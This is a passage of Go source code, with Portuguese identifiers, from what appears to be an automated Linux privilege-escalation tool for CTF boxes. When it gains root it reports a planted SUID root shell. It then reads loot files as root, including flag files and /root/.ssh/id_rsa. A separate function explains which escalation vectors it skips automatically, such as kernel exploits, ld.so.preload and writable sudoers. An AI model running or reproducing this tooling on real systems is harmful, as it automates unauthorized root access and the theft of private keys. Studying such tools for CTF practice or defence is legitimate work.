	e.c.add(Achado{
		FType: "privesc-auto-falhou", Sev: "info",
		Title:  fmt.Sprintf("escalada automática não obteve root (%d tentativa(s))", len(e.Tentativas)),
		Detail: e.resumoTentativas(),
		Fonte:  "privesc -escalar",
	})
	return false
}

func (e *Escalador) registrarVitoria(c candidato) {
	det := fmt.Sprintf("vetor: %s — comando: %s | shell SUID de root em %s (use: %s -p) | remova ao terminar: rm -f %s",
		c.vetor, c.desc, e.Shell, e.Shell, strings.Join(e.shells, " "))
	e.c.add(Achado{
		FType: "privesc-root", Sev: "crit",
		Title:  "ROOT obtido automaticamente via " + c.vetor,
		Detail: det,
		Cmds:   []string{e.Shell + " -p"},
		Fonte:  "privesc -escalar",
	})
	if out, ok := e.comoRoot("id"); ok {
		e.nota("info", "prova: "+strings.TrimSpace(out))
	}
	e.colherLoot()
}

func (e *Escalador) colherLoot() {
	for _, p := range []string{"/root/root.txt", "/root/flag.txt", "/root/proof.txt", "/root/.ssh/id_rsa"} {
		out, ok := e.comoRoot("cat " + p + " 2>/dev/null")
		conteudo := strings.TrimSpace(out)
		if !ok || conteudo == "" {
			continue
		}
		if jsonOut {
			emit("loot", ev{"path": p, "preview": primeirosBytes(conteudo, 200), "bytes": len(conteudo)})
		} else {
			fmt.Printf("[loot] %s: %s\n", p, primeirosBytes(conteudo, 200))
		}
	}
}

func primeirosBytes(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

func (e *Escalador) desfazer() {
	for i := len(e.limpar) - 1; i >= 0; i-- {
		e.limpar[i]()
	}
	e.limpar = nil
}

func (e *Escalador) avisarPolitica() {
	motivos := map[string]string{
		"privesc-kernel":              "exploit de kernel derruba o alvo quando erra a versão — confira a CVE e dispare à mão",
		"privesc-path":                "plantio no PATH depende de um processo privilegiado passar por ali: efeito indireto, sem hora certa",
		"privesc-sshkey":              "chave SSH é pivô por login, e atacar SSH está fora do escopo do playbook",
		"privesc-shadow":              "/etc/shadow legível é quebra offline (hashcrack), não escalada local",
		"privesc-suid-custom":         "SUID fora do catálogo é binário do autor do CTF: exige engenharia reversa, não tabela",
		"privesc-sudo-dir-escrevivel": "trocar de lugar um arquivo de sistema por fora do gerenciador de pacotes é invasivo demais para o automático — o mv e o sudo estão no relatório",
	}
	vistos := map[string]bool{}
	for _, a := range e.c.achados {
		if m, ok := motivos[a.FType]; ok && !vistos[a.FType] {
			vistos[a.FType] = true
			e.nota("info", "não tentado automaticamente ("+a.FType+"): "+m)
		}
		if a.FType == "privesc-writable" && a.Alvo == "/etc/ld.so.preload" {
			e.nota("info", "não tentado automaticamente (ld.so.preload): injeta biblioteca em TODO processo do sistema; uma .so errada inutiliza a máquina")
		}
		if a.FType == "privesc-writable" && (a.Alvo == "/etc/sudoers" || a.Alvo == "/etc/sudoers.d") {
			e.nota("info", "não tentado automaticamente ("+a.Alvo+"): o sudo recusa sudoers gravável por não-root e para de funcionar enquanto a regra estiver lá; só escala se você conseguir escrever ali JÁ como root")
		}
		if a.FType == "privesc-group" && (a.Alvo == "disk" || a.Alvo == "lxd") {
			e.nota("info", "não tentado automaticamente (grupo "+a.Alvo+"): escrita em dispositivo cru corrompe o filesystem; lxd exige importar imagem")
		}
	}
	if len(e.puladosSuid) > 0 {
		e.nota("info", "SUID sem tentativa automática ("+strings.Join(e.puladosSuid, ", ")+
			"): a técnica passa por sh -c, e o shell devolve o euid ao uid real antes de rodar o payload — o comando do GTFOBins continua no relatório para uso interativo")
	}
	if len(e.puladosEnv) > 0 {
		e.nota("info", "variável preservada pelo sudo sem tentativa automática ("+strings.Join(e.puladosEnv, ", ")+
			"): o plantio precisa do NOME do módulo ou da biblioteca que o comando carrega, e chutar isso é tentativa que nunca acerta — a receita literal está no relatório")
	}
	if e.c != nil && !e.c.modoSenha {
		for _, a := range e.c.achados {
			if strings.HasPrefix(a.FType, "privesc-sudo") && a.Sev == "high" {
				e.nota("info", "não tentado automaticamente (sudo com senha): há regra de sudo que exige senha e nenhuma foi validada — rode com -senha/-senha-arquivo se você já a descobriu")
				break
			}
		}
	}
}

func (e *Escalador) resumoTentativas() string {
	var partes []string
	for _, t := range e.Tentativas {
		partes = append(partes, t.Vetor+" ("+t.Erro+")")
	}
	if len(partes) == 0 {
		return "nenhum vetor executável"
	}
	return strings.Join(partes, "; ")
}

func (e *Escalador) nota(nivel, msg string) {
	if jsonOut {
		emit("log", ev{"msg": msg, "lvl": nivel})
		return
	}
	fmt.Fprintf(os.Stderr, "[escalada] %s\n", msg)
}
